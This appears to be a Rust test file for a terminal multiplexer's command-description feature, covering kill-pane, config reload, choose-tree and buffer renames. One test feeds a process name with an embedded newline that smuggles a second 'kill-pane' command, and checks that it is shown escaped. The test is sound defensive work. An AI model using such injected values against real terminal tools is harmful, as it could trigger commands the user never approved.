fn a_panes_command_stays_on_one_line() {
    let h = setup();
    *h.foreground.lock().unwrap() = Some("vim\nkill-pane %3".to_owned());
    assert_eq!(
        h.state.describe(&Command::KillPane { pane: P0 }, &[]),
        "kill-pane %0 (vim^Jkill-pane %3); if %0 is its window's only pane, that window closes, and if that was its session's last window, the session ends and its clients are detached"
    );
}

/// A reload of the server's own configuration.
const RELOAD: Command = Command::SourceFile {
    path: None,
    requester: None,
};

#[test]
fn a_reload_without_a_path_shows_the_servers_own_file() {
    let mut h = setup();
    h.state.reload.source = Some(ConfigSource::Explicit("/home/me/flummux.toml".into()));
    assert_eq!(
        described(&h, &RELOAD, &[]),
        "source-file \"/home/me/flummux.toml\""
    );
}

#[test]
fn a_reload_shows_every_file_it_may_read() {
    let mut h = setup();
    let locations = vec!["/a.toml".into(), "/b.toml".into()];
    h.state.reload.source = Some(ConfigSource::Search(locations));
    assert_eq!(
        described(&h, &RELOAD, &[]),
        "source-file \"/a.toml\" or \"/b.toml\""
    );
}

#[test]
fn choose_tree_is_described_by_name() {
    let h = setup();
    let tree = |template| Command::ChooseTree {
        client: ClientId(3),
        options: crate::command::tree_options(template),
    };
    assert_eq!(described(&h, &tree(None), &[]), "choose-tree");
    let template = crate::bindings::Template::parse("kill-pane -t '%%'", None).unwrap();
    assert_eq!(
        described(&h, &tree(Some(template)), &[]),
        "choose-tree: runs \"kill-pane -t '%%'\""
    );
}

#[test]
fn a_rename_onto_another_buffer_says_it_replaces_it() {
    use crate::state::buffers::tests::set;
    use crate::state::harness::INPUT_BACKLOG;
    let (mut h, _rx) = Harness::viewing(INPUT_BACKLOG);
    h.run(human(1), set(Some("n"), "x")).unwrap();
    h.run(human(1), set(Some("m"), "y")).unwrap();
    let rename = |to: &str| Command::RenameBuffer {
        name: Some("n".into()),
        new_name: to.into(),
        pin: None,
    };
    assert_eq!(
        h.state.describe(&rename("m"), &[]),
        "rename-buffer \"n\": renames it to \"m\", and replaces the buffer already called \"m\""
    );
    assert_eq!(
        h.state.describe(&rename("n"), &[]),
        "rename-buffer \"n\": renames it to \"n\""
    );
    assert_eq!(
        h.state.describe(&rename("k"), &[]),
        "rename-buffer \"n\": renames it to \"k\""
    );
}

#[test]
fn a_pinned_rename_says_it_replaces_what_its_pin_found() {
    use crate::command::BufferPin;
    use crate::state::buffers::tests::set;
    use crate::state::harness::INPUT_BACKLOG;
    let (mut h, _rx) = Harness::viewing(INPUT_BACKLOG);
    h.run(human(1), set(Some("m"), "y")).unwrap();
    let pinned = |renamed: Option<u64>, replaced: Option<u64>| Command::RenameBuffer {
        name: Some("n".into()),
        new_name: "m".into(),
        pin: Some([BufferPin(renamed), BufferPin(replaced)]),
    };
    let plain = "rename-buffer \"n\": renames it to \"m\"";
    let replacing =
        "rename-buffer \"n\": renames it to \"m\", and replaces the buffer already called \"m\"";
    let rows = [
        (pinned(Some(7), Some(8)), replacing),
        (pinned(Some(7), None), plain),
        (pinned(Some(7), Some(7)), plain),
        (pinned(None, Some(8)), replacing),
    ];
    for (cmd, line) in rows {
        assert_eq!(h.state.describe(&cmd, &[]), line, "{cmd:?}");
    }
}
